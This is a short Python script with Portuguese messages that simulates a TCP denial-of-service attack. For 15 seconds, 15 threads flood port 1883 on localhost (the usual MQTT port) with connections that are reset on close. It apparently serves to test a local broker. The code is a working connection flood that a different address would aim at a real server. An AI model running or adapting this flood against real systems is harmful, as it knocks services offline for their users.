import socket, time, threading

print("A simular ataque de DoS TCP durante 15s...")
fim = time.time() + 15

def flood():
    while time.time() < fim:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.2)
            s.connect(("127.0.0.1", 1883))
            s.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER, b'\x01\x00\x00\x00\x00\x00\x00\x00')
            s.close()
        except Exception:
            pass

threads = [threading.Thread(target=flood) for _ in range(15)]
for t in threads: t.start()
for t in threads: t.join()
print("DoS concluído!")
